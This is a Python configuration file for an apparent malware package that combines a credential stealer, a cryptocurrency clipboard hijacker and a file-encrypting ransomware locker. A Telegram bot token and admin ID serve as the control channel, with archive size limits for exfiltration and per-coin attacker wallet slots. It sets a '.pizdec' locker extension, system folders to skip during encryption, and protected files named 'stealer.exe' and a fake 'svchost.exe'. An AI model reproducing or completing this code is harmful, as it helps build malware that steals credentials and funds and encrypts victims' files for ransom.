# config.py
import os
import sys
from dotenv import load_dotenv


def _base_dir() -> str:
    if getattr(sys, "frozen", False):
        return os.path.dirname(sys.executable)
    return os.path.dirname(os.path.abspath(__file__))


def _meipass_dir() -> str:
    return getattr(sys, "_MEIPASS", _base_dir())


load_dotenv(os.path.join(_base_dir(), ".env"))
if not os.getenv("BOT_TOKEN"):
    load_dotenv(os.path.join(_meipass_dir(), ".env"))


def _int(name: str, default: int = 0) -> int:
    try:
        v = os.getenv(name, "")
        return int(v) if v else default
    except Exception:
        return default


def _opt_int(name: str):
    v = os.getenv(name, "").strip()
    if not v:
        return None
    try:
        return int(v)
    except Exception:
        return None


BOT_TOKEN = os.getenv("BOT_TOKEN", "")
ADMIN_ID = _int("ADMIN_ID", 0)
LOG_TOPIC_ID = _opt_int("LOG_TOPIC_ID")

INTERVAL_MIN = _int("INTERVAL_MIN", 10)
ZIP_LIMIT = _int("ZIP_LIMIT_MB", 49) * 1024 * 1024
HWID_SALT = os.getenv("HWID_SALT", "he_built_me")

CLIP_ADDRS = {
    "BTC":  os.getenv("CLIP_BTC", ""),
    "ETH":  os.getenv("CLIP_ETH", ""),
    "TRX":  os.getenv("CLIP_TRX", ""),
    "SOL":  os.getenv("CLIP_SOL", ""),
    "TON":  os.getenv("CLIP_TON", ""),
    "LTC":  os.getenv("CLIP_LTC", ""),
    "DOGE": os.getenv("CLIP_DOGE", ""),
    "XMR":  os.getenv("CLIP_XMR", ""),
}

DB_COPY_RETRIES = 5
DB_COPY_DELAY = 0.3

LOCAL = os.environ.get("LOCALAPPDATA", "")
APPDATA = os.environ.get("APPDATA", "")

LOCKER_EXT = ".pizdec"
LOCKER_SKIP_DIRS = {
    "windows", "program files", "program files (x86)",
    "programdata", "$recycle.bin", "system volume information",
    "boot", "recovery"
}
LOCKER_PROTECTED = {
    "aes.key", "stealer.exe", "python.exe", "pythonw.exe",
    "svchost.exe", "svchost.dat", "svchost.code", "decrypt.py", "DECRYPR.lnk"
}


def validate():
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN пуст — заполни .env")
    if not ADMIN_ID:
        raise RuntimeError("ADMIN_ID пуст — заполни .env")
